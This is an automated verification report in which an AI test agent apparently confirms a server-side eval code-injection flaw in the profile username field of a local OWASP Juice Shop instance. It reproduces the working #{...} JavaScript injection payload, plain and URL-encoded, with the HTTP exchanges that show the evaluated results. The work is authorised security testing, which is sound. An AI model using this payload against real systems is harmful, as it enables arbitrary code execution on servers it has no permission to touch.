# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html)
- **Run:** 2026-12-21 19:33 UTC · AppSec Verifier 0.1.0a1 (3d38da93, 2026-12-21) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-21 19:33 UTC
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Coverage** 1/1 scheduled findings started (100%)
- **Test agent** 5 model calls · 38.16s · $0.1759 at API prices
- **Presentation** 1 model call · 10.99s · $0.0794 at API prices
- **Evidence QA** 1 model call · 2.10s · $0.1039 at API prices

## Summary

🟥 **1 verified** · 1 of 110 findings selected · no rating changed

**Confirmed by assessment severity** 1 critical

**Coverage by category**

| Category | Selected | Tested | Verified | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- |
| Code injection | 1 | 1 | 1 | 0 | 0 | 0 | 0 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit.

### Code injection · 1 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-008](#t-008) · Server-side eval of user profile username — routes/userProfile.ts:65 | 🔴 Critical | Each control's freshly computed result appeared in its own answer. |

🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

## Tested findings

### Code injection

<a id="t-008"></a>
#### 🟥 T-008 · Server-side eval of user profile username — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-95 · injection | not-reviewed | 2026-12-21 19:34 UTC | [F-008](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-008) |

**What the test showed:** Eval injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 38, 48: 302; baseline input, read with /profile, steps 39, 49: 200; true condition, steps 40, 44, 50, 54: 302, the same answer; true condition, read with /profile, steps 41, 45, 51, 55: its result returned; false condition, steps 42, 46, 52, 56: 302, the same answer; false condition, read with /profile, steps 43, 47, 53, 57: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /profile` | account-1 | 302, 30 bytes |
| 4 | `GET /profile` | account-1 | 200, 5134 bytes |
| 5 | `POST /profile` | account-1 | 302, 30 bytes |
| 6 | `GET /profile` | account-1 | 200, 5132 bytes |
| 7 | `POST /profile` | account-1 | 302, 30 bytes |
| 8 | `GET /profile` | account-1 | 200, 5134 bytes |
| 9 | `POST /profile` | account-1 | 302, 30 bytes |
| 10 | `GET /profile` | account-1 | 200, 5132 bytes |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5137 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5135 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 500, 1044 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png](evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png)

![Evidence image evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png](evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-008-5117ad971d4ab2ce-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 44, 45, 46, 47, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57.

```text
Test agent's account: Attacker sets username to a #{...} JavaScript expression via POST /profile; on GET /profile the server evaluates it with eval() and renders the computed result into the page, proving arbitrary code execution as the Node process user.
```

**Normal request · step 38** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline profile update with plain username
```

```http
POST /profile HTTP/1.1

username=vrf7ee6f628-baseline

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**Normal request · step 39** · `GET /profile` as account-1 → 200, 5130 bytes

```text
Test agent: Baseline profile read shows no expression evaluation
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8
```

**Attack · step 40** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to #{...} expression computing 4919*2789
```

```http
POST /profile HTTP/1.1

username=#{(function(){return 'vrf7ee6f628_'+(4919*2789)})()}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**Outcome · step 41** · `GET /profile` as account-1 → 200, 5161 bytes

```text
Test agent: Profile page renders eval() result vrf7ee6f628_13719091
Verifier's observation: its result returned
⟦vrf7ee6f628_13719091⟧: eval()-computed multiplication result reflected in page
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

⟦vrf7ee6f628_13719091⟧
```

**Control · step 42** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to different expression 4919+2789
```

```http
POST /profile HTTP/1.1

username=#{(function(){return 'vrf7ee6f628_'+(4919+2789)})()}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**Control · step 43** · `GET /profile` as account-1 → 200, 5157 bytes

```text
Test agent: Profile page renders different eval() result vrf7ee6f628_7708
Verifier's observation: its result returned
⟦vrf7ee6f628_7708⟧: eval()-computed addition result, distinct from multiplication, proving live eva…
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

⟦vrf7ee6f628_7708⟧
```

**Normal request · step 48** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrf7ee6f628-baseline⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 49** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5130 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 44** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{(function(){return+'vrf7ee6f628_'+(4919*2790)})()}
input, decoded: username=#{(function(){return+'vrf7ee6f628_'+(4919*2790)})()}
Compared with the normal request in step 38: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7B%28function%28%29%7Breturn+%27vrf7ee6f628_%27%2B%284919%2A2790%29%7D%29%28%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 45** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5161 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 39: same status 200; the answer differs (5130 → 5161 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf7ee6f628_⟦13724010⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 46** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{(function(){return+'vrf7ee6f628_'+(4919+2790)})()}
input, decoded: username=#{(function(){return+'vrf7ee6f628_'+(4919+2790)})()}
Compared with the normal request in step 38: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7B%28function%28%29%7Breturn+%27vrf7ee6f628_%27%2B%284919%2B2790%29%7D%29%28%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 47** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5157 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 39: same status 200; the answer differs (5130 → 5157 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf7ee6f628_⟦7709⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**Attack · step 50** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{(function(){return+'vrf7ee6f628_'+(4919*2789)})()}
input, decoded: username=#{(function(){return+'vrf7ee6f628_'+(4919*2789)})()}
Compared with the normal request in step 38: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7B%28function%28%29%7Breturn+%27vrf7ee6f628_%27%2B%284919%2A2789%29%7D%29%28%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 51** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5161 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 39: same status 200; the answer differs (5130 → 5161 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf7ee6f628_⟦13719091⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 52** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{(function(){return+'vrf7ee6f628_'+(4919+2789)})()}
input, decoded: username=#{(function(){return+'vrf7ee6f628_'+(4919+2789)})()}
Compared with the normal request in step 38: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7B%28function%28%29%7Breturn+%27vrf7ee6f628_%27%2B%284919%2B2789%29%7D%29%28%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 53** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5157 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 39: same status 200; the answer differs (5130 → 5157 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf7ee6f628_⟦7708⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**Attack · step 54** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{(function(){return+'vrf7ee6f628_'+(4919*2790)})()}
input, decoded: username=#{(function(){return+'vrf7ee6f628_'+(4919*2790)})()}
Compared with the normal request in step 38: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7B%28function%28%29%7Breturn+%27vrf7ee6f628_%27%2B%284919%2A2790%29%7D%29%28%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 55** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5161 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 39: same status 200; the answer differs (5130 → 5161 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf7ee6f628_⟦13724010⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 56** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{(function(){return+'vrf7ee6f628_'+(4919+2790)})()}
input, decoded: username=#{(function(){return+'vrf7ee6f628_'+(4919+2790)})()}
Compared with the normal request in step 38: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7B%28function%28%29%7Breturn+%27vrf7ee6f628_%27%2B%284919%2B2790%29%7D%29%28%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 57** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5157 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 39: same status 200; the answer differs (5130 → 5157 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf7ee6f628_⟦7709⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5130 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5161 B · 200, 5157 B

the agent said: "Username field value #{expr} is passed to eval() server-side and the computed result is reflected into the rendered /profile page, proving arbitrary JS code evaluation (CWE-95)."
```

</details>

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-008-5117ad971d4ab2ce-exchanges.json`, `evidence/T-008-5117ad971d4ab2ce-poc.har`, `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png`, `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png` · [test details](#details-t-008)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-008"></a>
<details>
<summary>T-008: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 37
  path: /profile
  hypothesis: 'Username field value #{expr} is passed to eval() server-side and the computed result is reflected
    into the rendered /profile page, proving arbitrary JS code evaluation (CWE-95).'
```

**Test agent's explanation** (not proof)

```text
POST /profile with username set to a #{...} expression stored unvalidated, then GET /profile evals it server-side via routes/userProfile.ts:65. Boolean injection controls using arithmetic expressions embedded in #{(function(){return 'vrf7ee6f628_'+(expr)})()} produced responses whose length matched the expected evaluated product (true branch, length 5161) distinctly from the sum (false branch, length 5157) and baseline (5130), stably across two repetitions, proving the server executes attacker-supplied JavaScript via eval() rather than merely reflecting the input.
```

**Other observations** (not verified)

```text
First plan's control-character probe (steps 3-34) did not trigger an engine error, so proof relied on the expression_template arithmetic control instead.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>
